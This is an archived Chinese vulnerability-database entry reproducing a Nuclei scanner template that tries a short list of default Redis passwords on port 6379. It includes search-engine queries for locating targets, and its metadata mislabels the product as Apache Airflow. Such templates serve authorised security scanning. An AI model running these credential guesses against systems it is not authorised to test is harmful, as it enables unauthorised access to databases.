---
title: 'redis-default-logins: Redis - Default Logins'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Redis
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/redis-default-logins.yaml
biupoc_url: https://poc.biu.life/ti/ms0nzPi7HGvVqtBlN-RB_aO7kjin_26VnKC6TlrIMjTGNB51laOWUgFkWwlfJ2L_Fs8_iWWZF9RY9A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/redis-default-logins.yaml
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/projectdiscovery/nuclei-templates/issues/9342
- https://lindevs.com/install-nuclei-on-ubuntu
- https://github.com/projectdiscovery/nuclei/issues/6894
---

# redis-default-logins: Redis - Default Logins

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ms0nzPi7HGvVqtBlN-RB_aO7kjin_26VnKC6TlrIMjTGNB51laOWUgFkWwlfJ2L_Fs8_iWWZF9RY9A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Redis
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Redis service was accessed with easily guessed credentials.

## PoC

```yaml
id: redis-default-logins

info:
  name: Redis - Default Logins
  author: tarunKoyalwar
  severity: high
  description: |
    Redis service was accessed with easily guessed credentials.
  metadata:
    max-request: 6
    shodan-query:
      - product:"redis"
      - http.title:"airflow - dags" || http.html:"apache airflow"
      - http.title:"sign in - airflow"
    product: airflow
    vendor: apache
    fofa-query:
      - apache airflow
      - title="airflow - dags" || http.html:"apache airflow"
      - title="sign in - airflow"
    google-query:
      - intitle:"airflow - dags" || http.html:"apache airflow"
      - intitle:"sign in - airflow"
  tags: js,redis,default-login,network,vuln

javascript:
  - pre-condition: |
      isPortOpen(Host,Port)
    code: |
      var m = require("nuclei/redis");
      m.GetServerInfoAuth(Host,Port,Password);
    args:
      Host: "{{Host}}"
      Port: "6379"
      Password: "{{passwords}}"
    payloads:
      passwords:
        - ""
        - root
        - password
        - admin
        - iamadmin
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "redis_version"

      - type: word
        negative: true
        words:
          - "redis_mode:sentinel"
# digest: 490a004630440220674c74cc156555baa6c4490cb661ea5f4e9d6c89d11be7e59a32a11f7ec810e9022038fe799b537b92337796fb1e5a4d0647573121d7a5507ad2a3d9ec6a2bc18a82:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_redis-default-logins-redis-default-logins.yaml`](../../pocs/2025/2025_redis-default-logins-redis-default-logins.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/redis-default-logins.yaml
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/projectdiscovery/nuclei-templates/issues/9342
- https://lindevs.com/install-nuclei-on-ubuntu
- https://github.com/projectdiscovery/nuclei/issues/6894
